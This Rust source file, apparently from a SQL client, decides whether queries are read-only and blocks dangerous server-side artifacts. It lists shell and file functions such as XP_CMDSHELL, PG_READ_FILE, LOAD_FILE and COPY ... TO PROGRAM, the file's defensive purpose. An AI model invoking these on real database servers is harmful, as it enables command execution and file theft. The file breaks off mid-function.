//! SELECT-only classification and dangerous server-side artifact detection.
//!
//! Every verdict here is taken over every execution unit and every lexical
//! reading of it (see `statements`): a text is SELECT-only only when it is
//! SELECT-only however the destination engine could read it.

use super::side_effects::{SideEffect, first_side_effect};
use super::statements::{Destination, UnitViews, keyword_sequences, statement_words, unit_views};
use super::statistics::is_statistics_sentinel;
use crate::query::tokenizer::TokenKind;
use sqlly_core::DatabaseType;
use sqlly_lang::seclex::{LexEngine, View};

/// Byte range (into the original SQL) of the statement a classifier flagged, so
/// the editor can highlight the exact offending statement inline.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct BlockedSpan {
    pub start: usize,
    pub end: usize,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct SafetyClassification {
    pub select_only: bool,
    pub reason: Option<String>,
    /// Span of the first statement that caused a block (when not select-only).
    pub blocked_span: Option<BlockedSpan>,
}

impl SafetyClassification {
    pub fn reason_message(&self) -> Option<sqlly_core::DisplayMessage> {
        let reason = self.reason.as_deref()?;
        let key = if reason == "empty query" {
            "services.safety.classify.empty"
        } else if reason.contains("is not a read-only command") {
            "services.safety.classify.redis_write"
        } else if reason.starts_with("statement cannot be classified safely:") {
            "services.safety.classify.ambiguous"
        } else if reason.starts_with("statement could not be classified as SELECT") {
            "services.safety.classify.not_select"
        } else if reason.starts_with("SET statement changes more") {
            "services.safety.classify.session_set"
        } else if reason.starts_with("statement contains mutating keyword") {
            "services.safety.classify.mutating_keyword"
        } else if reason.starts_with("statement starts with") {
            "services.safety.classify.not_select_start"
        } else if reason.starts_with("CTE statement does not contain SELECT") {
            "services.safety.classify.cte_no_select"
        } else if reason.starts_with("statement uses server-side artifact") {
            "services.safety.classify.server_artifact"
        } else {
            return Some(sqlly_core::DisplayMessage::raw(reason));
        };
        let mut message = sqlly_core::DisplayMessage::new(key, reason);
        if !matches!(
            key,
            "services.safety.classify.empty" | "services.safety.classify.redis_write"
        ) {
            let reading = reason
                .split(" (as ")
                .nth(1)
                .and_then(|tail| tail.strip_suffix(" reads it)"))
                .unwrap_or("SQLLY");
            message = message.with_arg("reading", reading);
        }
        if let Some(keyword) = reason
            .split("statement contains mutating keyword ")
            .nth(1)
            .map(|tail| tail.split(' ').next().unwrap_or(tail))
        {
            message = message.with_arg("keyword", keyword);
        } else if let Some(keyword) = reason
            .split("statement starts with ")
            .nth(1)
            .map(|tail| tail.split(", not SELECT").next().unwrap_or(tail))
        {
            message = message.with_arg("keyword", keyword);
        } else if let Some(artifact) = reason.split("statement uses server-side artifact ").nth(1) {
            message = message.with_arg(
                "artifact",
                artifact.split(" (as ").next().unwrap_or(artifact),
            );
        } else if key == "services.safety.classify.redis_write" {
            if let Some((line, command)) = reason.split_once(": ") {
                message = message
                    .with_arg("line", line.trim_start_matches("line "))
                    .with_arg(
                        "command_name",
                        command.trim_end_matches(" is not a read-only command"),
                    );
            }
        } else if key == "services.safety.classify.ambiguous" {
            message = message.with_arg(
                "detail",
                reason.trim_start_matches("statement cannot be classified safely: "),
            );
        }
        Some(message)
    }

    fn blocked(reason: String, span: Option<BlockedSpan>) -> Self {
        SafetyClassification {
            select_only: false,
            reason: Some(reason),
            blocked_span: span,
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum StatementKindHint {
    Select,
    Dml,
    Ddl,
    Other,
}

/// First keyword of the first statement, read for any engine.
pub fn statement_kind_hint(sql: &str) -> StatementKindHint {
    kind_hint(sql, Destination::Anywhere)
}

/// First keyword of the first statement, read as `db` reads it.
pub fn statement_kind_hint_for(db: DatabaseType, sql: &str) -> StatementKindHint {
    if db.is_dax() {
        return match super::dax::first_non_query(sql) {
            None => StatementKindHint::Select,
            Some(_) => StatementKindHint::Other,
        };
    }
    if db.is_kql() {
        return match super::kusto::first_non_read(sql) {
            None => StatementKindHint::Select,
            Some(_) if super::kusto::changes_schema(sql) => StatementKindHint::Ddl,
            Some(found) if found.access == super::kusto::KustoAccess::Write => {
                StatementKindHint::Dml
            }
            Some(_) => StatementKindHint::Other,
        };
    }
    if db.is_document_store() {
        return match super::docstore::judge(db, sql) {
            super::docstore::Judgement::Read => StatementKindHint::Select,
            super::docstore::Judgement::Write { .. } => StatementKindHint::Dml,
            super::docstore::Judgement::Unjudged => StatementKindHint::Other,
        };
    }
    let hint = kind_hint(sql, Destination::Engine(db));
    if db.is_http_warehouse() {
        return match (super::read_only::read_only_violation(db, sql), hint) {
            (None, _) => StatementKindHint::Select,
            // A query that acts through a function it calls.
            (Some(_), StatementKindHint::Select) => StatementKindHint::Other,
            (Some(_), hint) => hint,
        };
    }
    hint
}

/// Whether any statement in `sql` (read as `db` reads it) creates, alters,
/// drops or renames an object, so the object explorer and IntelliSense
/// catalog are stale once it has run. `ALTER TABLE ... ADD COLUMN` counts;
/// GRANT/REVOKE and TRUNCATE leave the tree's shape alone and do not.
/// Property graph DDL counts too (`CREATE PROPERTY GRAPH`, and Apache AGE's
/// `SELECT create_graph('g')` family), so graph IntelliSense reloads.
pub fn changes_schema_for(db: DatabaseType, sql: &str) -> bool {
    // Nothing that could change a semantic model is ever sent.
    if db.is_dax() {
        return false;
    }
    if db.is_kql() {
        return super::kusto::changes_schema(sql);
    }
    // The explorer lists containers on demand; nothing is cached to go stale.
    if db.is_document_store() {
        return false;
    }
    match db.connection_kind() {
        sqlly_core::ConnectionKind::SnowflakeHttp => return super::snowflake::changes_schema(sql),
        sqlly_core::ConnectionKind::BigQueryHttp => return super::bigquery::changes_schema(sql),
        sqlly_core::ConnectionKind::DatabricksHttp => {
            return super::databricks::changes_schema(sql);
        }
        sqlly_core::ConnectionKind::RedshiftWire => return super::redshift::changes_schema(sql),
        _ => {}
    }
    let age = db.connection_kind() == sqlly_core::ConnectionKind::PostgresWire;
    unit_views(sql, Destination::Engine(db)).iter().any(|u| {
        statement_words(u.views.primary())
            .into_iter()
            .filter(|s| !is_statistics_sentinel(&u.unit.text[s.start..s.end]))
            .any(|s| {
                let is_schema_verb = |k: &str| matches!(k, "CREATE" | "ALTER" | "DROP" | "RENAME");
                if age && s.words.iter().any(|w| AGE_GRAPH_DDL.contains(&w.as_str())) {
                    return true;
                }
                match s.words.first().map(String::as_str) {
                    Some(first) if is_schema_verb(first) => true,
                    // T-SQL control flow wraps DDL in one statement:
                    // `IF OBJECT_ID('t') IS NOT NULL DROP TABLE t`.
                    Some("IF" | "BEGIN" | "ELSE" | "WHILE") => {
                        s.keywords.iter().any(|k| is_schema_verb(k))
                    }
                    _ => false,
                }
            })
    })
}

/// Apache AGE functions that create or drop a graph or label (each a
/// PostgreSQL schema or table under the hood), uppercased.
const AGE_GRAPH_DDL: &[&str] = &[
    "CREATE_GRAPH",
    "DROP_GRAPH",
    "CREATE_VLABEL",
    "CREATE_ELABEL",
    "DROP_LABEL",
    "ALTER_GRAPH",
];

fn kind_hint(sql: &str, dest: Destination) -> StatementKindHint {
    let units = unit_views(sql, dest);
    let first = units.first().and_then(|u| {
        keyword_sequences(u.views.primary())
            .into_iter()
            .find(|s| !is_statistics_sentinel(&u.unit.text[s.start..s.end]))
            .and_then(|s| s.keywords.first().cloned())
    });
    match first.as_deref() {
        Some("SELECT" | "WITH" | "SHOW" | "EXPLAIN") => StatementKindHint::Select,
        Some("CREATE" | "ALTER" | "DROP" | "RENAME" | "TRUNCATE" | "GRANT" | "REVOKE") => {
            StatementKindHint::Ddl
        }
        Some("INSERT" | "UPDATE" | "DELETE" | "MERGE" | "REPLACE") => StatementKindHint::Dml,
        _ => StatementKindHint::Other,
    }
}

/// SELECT-only classification when the destination engine is unknown: the
/// text must be SELECT-only under every modelled engine's reading.
pub fn classify_select_only(sql: &str) -> SafetyClassification {
    classify(sql, Destination::Anywhere, 0)
}

/// SELECT-only classification for text bound for `db`: every execution unit
/// the driver would send, under every reading the engine could apply.
pub fn classify_select_only_for(db: DatabaseType, sql: &str) -> SafetyClassification {
    if db.is_command_engine() {
        return match super::redis::first_write_command(sql) {
            None if sql.trim().is_empty() => {
                SafetyClassification::blocked("empty query".to_string(), None)
            }
            None => SafetyClassification {
                select_only: true,
                reason: None,
                blocked_span: None,
            },
            Some((line, name)) => SafetyClassification::blocked(
                format!("line {line}: {name} is not a read-only command"),
                None,
            ),
        };
    }
    if db.is_dax() {
        return match super::dax::first_non_query(sql) {
            None if sql.trim().is_empty() => {
                SafetyClassification::blocked("empty query".to_string(), None)
            }
            None => SafetyClassification {
                select_only: true,
                reason: None,
                blocked_span: None,
            },
            Some(found) => {
                let hint = found.name_hint(sql).map(|hint| format!("; {hint}"));
                SafetyClassification::blocked(
                    format!(
                        "line {}: {} does not start a query{}",
                        found.line,
                        found.name,
                        hint.unwrap_or_default()
                    ),
                    Some(BlockedSpan {
                        start: found.start,
                        end: found.end,
                    }),
                )
            }
        };
    }
    if db.is_kql() {
        return match super::kusto::first_non_read(sql) {
            None if sql.trim().is_empty() => {
                SafetyClassification::blocked("empty query".to_string(), None)
            }
            None => SafetyClassification {
                select_only: true,
                reason: None,
                blocked_span: None,
            },
            Some(found) => SafetyClassification::blocked(
                format!(
                    "line {}: {} is not a read-only command: it {}",
                    found.line, found.name, found.reason
                ),
                Some(BlockedSpan {
                    start: found.start,
                    end: found.end,
                }),
            ),
        };
    }
    if db.is_document_store() {
        return classify_docstore(db, sql);
    }
    if db.is_http_warehouse() {
        return classify_http_warehouse(db, sql);
    }
    let classification = classify(sql, Destination::Engine(db), 0);
    if classification.select_only
        && db.connection_kind() == sqlly_core::ConnectionKind::RedshiftWire
        && let Some(found) = super::redshift::first_side_effect(sql)
    {
        return SafetyClassification::blocked(
            format!("{} is not allowed because {}", found.name, found.reason),
            Some(found.span),
        );
    }
    classification
}

fn classify_docstore(db: DatabaseType, text: &str) -> SafetyClassification {
    use super::docstore::{Judgement, judge};
    if text.trim().is_empty() {
        return SafetyClassification::blocked("empty query".to_string(), None);
    }
    match judge(db, text) {
        Judgement::Read => SafetyClassification {
            select_only: true,
            reason: None,
            blocked_span: None,
        },
        Judgement::Write { line, name, span } => SafetyClassification::blocked(
            format!("line {line}: {name} is not a read-only command"),
            Some(span),
        ),
        Judgement::Unjudged => SafetyClassification::blocked(
            format!(
                "a {} request is treated as a change until its client has read it",
                db.display_name()
            ),
            None,
        ),
    }
}

/// No server-side layer stands behind the gate on these engines, so it
/// refuses everything their own classifier does not recognise as a read.
fn classify_http_warehouse(db: DatabaseType, sql: &str) -> SafetyClassification {
    if unit_views(sql, Destination::Engine(db)).is_empty() {
        return SafetyClassification::blocked("empty query".to_string(), None);
    }
    match super::read_only::read_only_violation(db, sql) {
        None => SafetyClassification {
            select_only: true,
            reason: None,
            blocked_span: None,
        },
        Some(found) => SafetyClassification::blocked(
            format!("{} is not allowed because {}", found.name, found.reason),
            Some(found.span),
        ),
    }
}

/// `depth`: how many texts of SQL inside SQL surround `sql`.
pub(super) fn classify(sql: &str, dest: Destination, depth: usize) -> SafetyClassification {
    let units = unit_views(sql, dest);
    if units.is_empty() {
        return SafetyClassification::blocked("empty query".to_string(), None);
    }
    let mut saw_statement = false;
    for unit in &units {
        let whole = unit.map_span(0, unit.unit.text.len());
        let whole = Some(BlockedSpan {
            start: whole.0,
            end: whole.1,
        });
        if let Some(reason) = unit.views.ambiguity() {
            return SafetyClassification::blocked(
                format!("statement cannot be classified safely: {reason}"),
                whole,
            );
        }
        for view in &unit.views.views {
            match classify_view(unit, view, dest, depth) {
                ViewVerdict::Blocked(classification) => return classification,
                ViewVerdict::SelectOnly { statements } => saw_statement |= statements > 0,
            }
        }
    }
    if !saw_statement {
        return SafetyClassification::blocked("empty query".to_string(), None);
    }
    SafetyClassification {
        select_only: true,
        reason: None,
        blocked_span: None,
    }
}

enum ViewVerdict {
    SelectOnly { statements: usize },
    Blocked(SafetyClassification),
}

fn classify_view(unit: &UnitViews, view: &View, dest: Destination, depth: usize) -> ViewVerdict {
    let text = &unit.unit.text;
    let reading = |reason: String| {
        if view.primary {
            reason
        } else {
            format!("{reason} (as {} reads it)", view.reading)
        }
    };
    let mut counted = 0usize;
    for statement in statement_words(view) {
        let (start, end) = unit.map_span(statement.start, statement.end);
        let span = Some(BlockedSpan { start, end });
        // The Include Statistics sentinels the app adds around a run are
        // read-only session snapshots; recognized only as whole statements,
        // exactly as the engine bounds them.
        if is_statistics_sentinel(&text[statement.start..statement.end]) {
            continue;
        }
        counted += 1;
        // `IF … SELECT … ELSE SELECT …` and `PRINT`: they read when nothing in
        // them is a verb, and the scan for verbs below covers the whole text.
        let conditional = view.engine == LexEngine::TSql
            && match statement.words.first().map(String::as_str) {
                Some("PRINT") => true,
                Some("IF" | "ELSE") => statement
                    .words
                    .iter()
                    .any(|word| matches!(word.as_str(), "SELECT" | "PRINT")),
                _ => false,
            };
        if conditional {
            if let Some(keyword) = statement
                .keywords
                .iter()
                .find(|keyword| is_mutating_keyword(keyword))
            {
                return ViewVerdict::Blocked(SafetyClassification::blocked(
                    reading(format!("statement contains mutating keyword {keyword}")),
                    span,
                ));
            }
            continue;
        }
        let Some(first) = statement.keywords.first() else {
            return ViewVerdict::Blocked(SafetyClassification::blocked(
                reading("statement could not be classified as SELECT".to_string()),
                span,
            ));
        };
        // A session-scoped `SET` (`SET NOCOUNT ON`) changes how this session
        // reports or plans, never data: allowed when every option it sets is
        // on the safe list. Its own `SET` is the only mutating keyword it may
        // carry.
        if first == "SET" && statement.words.first() == Some(first) {
            let span_in_text = statement.start..statement.end;
            let live = &view.shadow[span_in_text.clone()];
            if !set_segments_are_session_scoped(&text[span_in_text], live) {
                return ViewVerdict::Blocked(SafetyClassification::blocked(
                    reading(
                        "SET statement changes more than this session's reporting and \
                         planning options"
                            .to_string(),
                    ),
                    span,
                ));
            }
            if let Some(keyword) = statement
                .keywords
                .iter()
                .find(|keyword| *keyword != "SET" && is_mutating_keyword(keyword))
            {
                return ViewVerdict::Blocked(SafetyClassification::blocked(
                    reading(format!("statement contains mutating keyword {keyword}")),
                    span,
                ));
            }
            continue;
        }
        // `USE <db>` is a session context switch, not a data change — allow it
        // under a SELECT-only policy (any real mutation after it is still
        // caught by the mutating-keyword scan below).
        if !matches!(first.as_str(), "SELECT" | "WITH" | "USE") {
            return ViewVerdict::Blocked(SafetyClassification::blocked(
                reading(format!("statement starts with {first}, not SELECT")),
                span,
            ));
        }
        if first == "WITH" && !statement.keywords.iter().any(|keyword| keyword == "SELECT") {
            return ViewVerdict::Blocked(SafetyClassification::blocked(
                reading("CTE statement does not contain SELECT".to_string()),
                span,
            ));
        }
        if let Some(keyword) = statement
            .keywords
            .iter()
            .find(|keyword| is_mutating_keyword(keyword))
        {
            return ViewVerdict::Blocked(SafetyClassification::blocked(
                reading(format!("statement contains mutating keyword {keyword}")),
                span,
            ));
        }
        // `KILL (SELECT 53)`: the first keyword is not the statement when a
        // word that is none comes before it.
        if let Some(lead) = statement.words.first()
            && lead != first
            && !READ_LEADS.contains(&lead.as_str())
        {
            return ViewVerdict::Blocked(SafetyClassification::blocked(
                reading(format!("statement starts with {lead}, not SELECT")),
                span,
            ));
        }
    }

    // Statements can be read-shaped and still reach the server's file system
    // or shell (OPENROWSET(BULK ...), pg_read_file(...), COPY ... TO
    // PROGRAM). A SELECT-only policy exists so a connection is safe to point
    // at production, so those artifacts are refused too.
    if let Some(artifact) = dangerous_artifact_in(view) {
        let (start, end) = unit.map_span(artifact.span.start, artifact.span.end);
        return ViewVerdict::Blocked(SafetyClassification::blocked(
            reading(format!(
                "statement uses server-side artifact {}",
                artifact.name
            )),
            Some(BlockedSpan { start, end }),
        ));
    }
    if let Some(effect) = first_side_effect(text, view, dest, depth) {
        let (reason, artifact) = match effect {
            SideEffect::Verb(a) => (format!("statement contains mutating keyword {}", a.name), a),
            SideEffect::Function(a) => {
                (format!("statement uses server-side artifact {}", a.name), a)
            }
        };
        let (start, end) = unit.map_span(artifact.span.start, artifact.span.end);
        return ViewVerdict::Blocked(SafetyClassification::blocked(
            reading(reason),
            Some(BlockedSpan { start, end }),
        ));
    }
    ViewVerdict::SelectOnly {
        statements: counted,
    }
}

/// Whether `sql` holds nothing but `SET` statements, under every reading, for
/// an engine that takes a `SET` back with the transaction around it. Its `SET`
/// takes no expression there, so it calls nothing; elsewhere `SET @x = f()`
/// runs a function and the answer is no. Says nothing about what is set: ask
/// [`classify_select_only_for`] first.
pub fn is_session_set_batch(db: DatabaseType, sql: &str) -> bool {
    use sqlly_core::ConnectionKind::{PostgresWire, RedshiftWire};
    if !matches!(db.connection_kind(), PostgresWire | RedshiftWire) || sql.contains('(') {
        return false;
    }
    let units = unit_views(sql, Destination::Engine(db));
    !units.is_empty()
        && units.iter().all(|u| {
            u.views.ambiguity().is_none()
                && u.views.views.iter().all(|view| {
                    let statements = statement_words(view);
                    !statements.is_empty()
                        && statements.iter().all(|s| {
                            s.words.first().is_some_and(|w| w == "SET")
                                && !s.words.iter().any(|w| w == "SELECT" || w == "WITH")
                        })
                })
        })
}

/// Whether `sql` does more on `db` than read and steer its own session. `USE`,
/// `SET` for the session, the begin or end of a transaction, and statements
/// that show something act on nothing by themselves; next to a statement that
/// acts, that one counts. What is not known for sure acts. A `SET` is judged
/// by its form also where [`classify_select_only_for`] takes it for a read.
pub fn acts_beyond_session(db: DatabaseType, sql: &str) -> bool {
    let reads = classify_select_only_for(db, sql).select_only;
    // A command of Kusto begins with a dot, which is no word: `.set-or-append`.
    // DAX has none of the statements below.
    if db.is_kql() || db.is_dax() || db.is_command_engine() {
        return !reads && !sql.trim().is_empty();
    }
    let dest = Destination::Engine(db);
    let units = unit_views(sql, dest);
    let sets_more = units.iter().any(|unit| {
        unit.views.views.iter().any(|view| {
            statement_words(view).iter().any(|statement| {
                let span = statement.start..statement.end;
                let live = &view.shadow[span.clone()];
                statement.words.first().is_some_and(|word| word == "SET")
                    && !is_statistics_sentinel(&unit.unit.text[span])
                    && set_segments(live)
                        .into_iter()
                        .any(|own| is_set(&live[own.clone()]) && !sets_the_session(&live[own]))
            })
        })
    });
    if sets_more || reads {
        return sets_more;
    }
    units.iter().any(|unit| {
        let text = &unit.unit.text;
        let acts = |view: &View| {
            dangerous_artifact_in(view).is_some()
                || first_side_effect(text, view, dest, 0).is_some()
                || statement_words(view).iter().any(|statement| {
                    let span = statement.start..statement.end;
                    !steers_or_shows(view.engine, &view.shadow[span.clone()], &statement.words)
                        && !classify_select_only_for(db, &text[span]).select_only
                })
        };
        unit.views.ambiguity().is_some() || unit.views.views.iter().any(acts)
    })
}

/// Whether one statement, `live` without its comments and texts, only steers
/// its session or shows something.
fn steers_or_shows(engine: LexEngine, live: &str, words: &[String]) -> bool {
    let words: Vec<&str> = words.iter().map(String::as_str).collect();
    let Some((first, rest)) = words.split_first() else {
        return false;
    };
    // Snowflake chains statements with `->>`.
    if live.contains("->>") {
        return false;
    }
    let calls = live.contains('(');
    // T-SQL runs a next statement without a separator before it.
    let acts = rest.iter().any(|word| is_mutating_keyword(word));
    let separated = engine != LexEngine::TSql;
    match *first {
        "USE" => uses_a_place(live),
        "SET" => set_segments(live)
            .into_iter()
            .all(|own| is_set(&live[own.clone()]) && sets_the_session(&live[own])),
        "BEGIN" | "START" | "COMMIT" | "ROLLBACK" => {
            const OWN: [&str; 13] = [
                "TRAN",
                "TRANSACTION",
                "WORK",
                "AND",
                "NO",
                "CHAIN",
                "RELEASE",
                "TO",
                "SAVEPOINT",
                "WITH",
                "DELAYED_DURABILITY",
                "ON",
                "OFF",
            ];
            let mut named = false;
            !acts
                && rest.iter().enumerate().all(|(at, word)| {
                    let has_a_name = at > 0
                        && matches!(rest[at - 1], "TRAN" | "TRANSACTION" | "TO" | "SAVEPOINT");
                    OWN.contains(word) || (has_a_name && !std::mem::replace(&mut named, true))
                })
        }
        "SAVEPOINT" => separated && !calls && rest.len() <= 1,
        // `SHOW CREATE TABLE t` and `SHOW GRANTS` have such words in them.
        "SHOW" => separated && !calls && !rest.contains(&"INTO"),
        "DESCRIBE" | "DESC" => {
            let of_a_statement = |word: &&str| {
                matches!(
                    *word,
                    "ANALYZE"
                        | "CALL"
                        | "EXTENDED"
                        | "FORMAT"
                        | "FOR"
                        | "REPLACE"
                        | "SELECT"
                        | "WITH"
                )
            };
            separated && !calls && !acts && rest.len() <= 4 && !rest.iter().any(of_a_statement)
        }
        "TABLE" => separated && !calls && !acts && rest.len() <= 3,
        "VALUES" => {
            separated
                && rest
                    .iter()
                    .all(|word| matches!(*word, "ROW" | "NULL" | "TRUE" | "FALSE"))
        }
        _ => false,
    }
}

/// Whether `live` is as a whole a `USE` of one database, schema, role or
/// warehouse.
fn uses_a_place(live: &str) -> bool {
    let parts = signs_and_words(live);
    let parts: Vec<&str> = parts.iter().map(String::as_str).collect();
    match parts.as_slice() {
        ["USE", name] => is_plain_name(name),
        [
            "USE",
            "CATALOG" | "DATABASE" | "ROLE" | "SCHEMA" | "WAREHOUSE",
            path @ ..,
        ] => is_plain_path(path),
        _ => false,
    }
}

/// Whether `live`, one statement that begins with `SET`, is as a whole one of
/// the forms known to set something for the session only. Any other is not.
fn sets_the_session(live: &str) -> bool {
    if live.to_ascii_uppercase().contains("PASSWORD") {
        return false;
    }
    let parts = signs_and_words(live);
    let parts: Vec<&str> = parts.iter().map(String::as_str).collect();
    let of_the_server = parts.iter().flat_map(|part| part.split('.')).any(|name| {
        matches!(
            name.trim_start_matches('@'),
            "GLOBAL" | "PERSIST" | "PERSIST_ONLY"
        )
    });
    let ["SET", parts @ ..] = parts.as_slice() else {
        return false;
    };
    if of_the_server {
        return false;
    }
    match without_scope(parts) {
        ["ROLE", role] => is_plain_name(role) || *role == "''",
        ["TRANSACTION", how @ ..] => {
            const HOW: [&str; 13] = [
                "ISOLATION",
                "LEVEL",
                "READ",
                "ONLY",
                "WRITE",
                "COMMITTED",
                "UNCOMMITTED",
                "REPEATABLE",
                "SERIALIZABLE",
                "SNAPSHOT",
                "NOT",
                "DEFERRABLE",
                ",",
            ];
            !how.is_empty() && how.iter().all(|word| HOW.contains(word))
        }
        [option, "ON" | "OFF"] => is_plain_name(option),
        ["IDENTITY_INSERT", table @ .., "ON" | "OFF"] => is_plain_path(table),
        // `ANSI_NULLS, ANSI_WARNINGS ON`
        [options @ .., "ON" | "OFF"] if options.contains(&",") && !options.contains(&"=") => {
            options
                .split(|part| *part == ",")
                .enumerate()
                .all(|(at, option)| match option {
                    ["STATISTICS", option] if at == 0 => is_plain_name(option),
                    [option] => is_plain_name(option),
                    _ => false,
                })
        }
        ["STATISTICS", option, "ON" | "OFF"] => is_plain_name(option),
        ["TIME", "ZONE", value @ ..] => is_plain_value(value),
        [option, value @ ..]
            if SESSION_SET_OPTIONS.contains(&option.to_ascii_lowercase().as_str())
                && is_plain_value(value) =>
        {
            true
        }
        [name, "TO", values @ ..] => {
            is_plain_name(name) && values.split(|part| *part == ",").all(is_plain_value)
        }
        parts => {
            let mut items = parts.split(|part| *part == ",");
            items.next().is_some_and(is_plain_assignment)
                // `search_path = a, b` goes on with values.
                && items.all(|item| is_plain_assignment(item) || is_plain_value(item))
        }
    }
}

/// What a `SET` says after a leading `SESSION` or `LOCAL`.
fn without_scope<'a, 'b>(parts: &'a [&'b str]) -> &'a [&'b str] {
    match parts {
        ["SESSION" | "LOCAL", rest @ ..] if rest.len() > 1 => rest,
        _ => parts,
    }
}

fn is_plain_name(part: &str) -> bool {
    let is_word = part.starts_with(|c: char| c.is_alphabetic() || "_@$".contains(c));
    part == "[]" || (is_word && !is_mutating_keyword(part))
}

/// Names with dots between them, such as `[dbo].[t]`.
fn is_plain_path(parts: &[&str]) -> bool {
    parts.split(|part| *part == ".").all(|name| match name {
        [name] => is_plain_name(name),
        _ => false,
    })
}

fn is_plain_number(part: &str) -> bool {
    part.starts_with(|c: char| c.is_ascii_digit())
        && (part.parse::<f64>().is_ok()
            || part
                .strip_prefix("0X")
                .is_some_and(|digits| digits.chars().all(|c| c.is_ascii_hexdigit())))
}

/// A single name, number or text.
fn is_plain_value(value: &[&str]) -> bool {
    match value {
        ["''"] | ["N", "''"] => true,
        ["-" | "+", number] => is_plain_number(number),
        [value] => is_plain_name(value) || is_plain_number(value),
        _ => false,
    }
}

fn is_plain_assignment(item: &[&str]) -> bool {
    match without_scope(item) {
        [name, "=", value @ ..] | [name, ":", "=", value @ ..] => {
            is_plain_name(name) && is_plain_value(value)
        }
        _ => false,
    }
}

/// The words and signs of `live` in upper case, a text as `''` and a quoted
/// name as `[]`. A name with dots in it is one word unless it is quoted.
fn signs_and_words(live: &str) -> Vec<String> {
    let in_word = |c: char| c.is_alphanumeric() || "_@$".contains(c);
    let live = live.trim().trim_end_matches(';');
    let mut parts = Vec::new();
    let mut chars = live.chars().peekable();
    while let Some(c) = chars.next() {
        if c.is_whitespace() {
            continue;
        }
        parts.push(match c {
            '\'' if chars.any(|c| c == '\'') => "''".to_string(),
            '[' if chars.any(|c| c == ']') => "[]".to_string(),
            c if in_word(c) => {
                let mut word = String::from(c);
                while let Some(next) = chars.next_if(|c| in_word(*c) || *c == '.') {
                    word.push(next);
                }
                word.to_ascii_uppercase()
            }
            c => c.to_string(),
        });
    }
    parts
}

/// Words outside the keyword table that may come before the `SELECT` of a
/// statement that only reads. `DELIMITER` is an instruction to a MySQL client
/// that no server runs.
const READ_LEADS: &[&str] = &[
    "ANALYZE",
    "DELIMITER",
    "DESC",
    "DESCRIBE",
    "EXPLAIN",
    "SHOW",
    "SUMMARIZE",
    "VALUES",
];

/// Whether `sql` is exactly one statement for `db`: one execution unit, read
/// unambiguously, and a single `;`-delimited statement under every lexical
/// reading. T-SQL runs statements without separators, so on SQL Server this
/// cannot rule out a second verb — pair it with a SELECT-only or compile-only
/// execution when that matters. Statements chained with `->>` on Snowflake
/// are several.
///
/// Callers put `EXPLAIN` or `DESCRIBE` in front of the text. DuckDB and libSQL
/// take one statement at a time, and a change in parentheses is more than one
/// there: `EXPLAIN ANALYZE WITH a AS (DELETE …) SELECT …` would run it.
pub fn is_single_statement_for(db: DatabaseType, sql: &str) -> bool {
    let units = unit_views(sql, Destination::Engine(db));
    let chains = db.connection_kind() == sqlly_core::ConnectionKind::SnowflakeHttp;
    units.len() == 1
        && !sqlly_lang::seclex::unit_holds_nested_change(sql, db)
        && units.iter().all(|u| {
            u.views.ambiguity().is_none()
                && u.views.views.iter().all(|view| {
                    keyword_sequences(view).len() == 1
                        && !(chains && super::snowflake::has_chain(view))
                })
        })
}

/// A statement or function that reads/writes the SERVER's file system, runs
/// programs server-side, or loads code — flagged by [`find_dangerous_artifact`]
/// even when the statement is otherwise read-shaped.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct DangerousArtifact {
    /// Uppercase name of the artifact, for the refusal message.
    pub name: String,
    /// Span of the artifact token itself, so the editor can highlight it.
    pub span: BlockedSpan,
}

/// Functions/procedures with server-side file, shell, or code-loading effects,
/// matched wherever they appear as an identifier.
const DANGEROUS_FUNCTIONS: &[&str] = &[
    // SQL Server
    "XP_CMDSHELL",
    "SP_CONFIGURE",
    "SP_OACREATE",
    "SP_OAMETHOD",
    "OPENROWSET",
    "OPENDATASOURCE",
    // MySQL / MariaDB
    "LOAD_FILE",
    "OUTFILE",
    "DUMPFILE",
    // PostgreSQL
    "PG_READ_FILE",
    "PG_READ_BINARY_FILE",
    "PG_LS_DIR",
    "LO_IMPORT",
    "LO_EXPORT",
    // SQLite
    "LOAD_EXTENSION",
    "READFILE",
    "WRITEFILE",
];

/// Statement-leading words with server-side effects that the keyword-sequence
/// scan cannot see (they lex as identifiers, so a `COPY (SELECT 1) TO PROGRAM
/// 'cmd'` batch otherwise looks like it "starts with SELECT").
const DANGEROUS_LEADS: &[&str] = &[
    "COPY",      // PostgreSQL: server-side file/program I/O (and table loads)
    "LOAD",      // MySQL: LOAD DATA / LOAD XML
    "ATTACH",    // SQLite: attaches a writable database file
    "DETACH",    // SQLite
    "INSTALL",   // MySQL plugin loading
    "UNINSTALL", // MySQL
    "CALL",      // MySQL/PostgreSQL procedure execution (EXEC's counterpart)
    "DO",        // PostgreSQL anonymous code block / MySQL expression exec
];

/// The first dangerous server-side artifact in the batch under any engine's
/// reading: a [`DANGEROUS_FUNCTIONS`] identifier anywhere, or a
/// [`DANGEROUS_LEADS`] word leading a statement. Names inside string literals
/// and comments are inert; executable MySQL/MariaDB comment payloads are live
/// code in the readings that run them; quoted/bracketed spellings are
/// normalized before matching, so `[xp_cmdshell]` and `"OPENROWSET"` are
/// still caught.
pub fn find_dangerous_artifact(sql: &str) -> Option<DangerousArtifact> {
    dangerous_artifact(sql, Destination::Anywhere)
}

/// [`find_dangerous_artifact`] for text bound for `db`.
pub fn find_dangerous_artifact_for(db: DatabaseType, sql: &str) -> Option<DangerousArtifact> {
    // KQL has no server file-system or shell functions; its writes are
    // management commands, which the read-only classifier judges.
    // A semantic model only ever receives queries.
    if db.is_kql() || db.is_dax() {
        return None;
    }
    dangerous_artifact(sql, Destination::Engine(db))
}

fn dangerous_artifact(sql: &str, dest: Destination) -> Option<DangerousArtifact> {
    for unit in unit_views(sql, dest) {
        for view in &unit.views.views {
            if let Some(mut artifact) = dangerous_artifact_in(view) {
                let (start, end) = unit.map_span(artifact.span.start, artifact.span.end);
                artifact.span = BlockedSpan { start, end };
                return Some(artifact);
            }
        }
    }
    None
}

fn dangerous_artifact_in(view: &View) -> Option<DangerousArtifact> {
    let mut at_statement_start = true;
    for token in view.tokens() {
        match token.kind {
            TokenKind::Comment | TokenKind::Whitespace => continue,
            TokenKind::Identifier | TokenKind::Keyword => {
                let name = normalize_artifact_name(token.text);
                let lead_hit = at_statement_start && DANGEROUS_LEADS.contains(&name.as_str());
                if lead_hit || DANGEROUS_FUNCTIONS.contains(&name.as_str()) {
                    return Some(DangerousArtifact {
                        name,
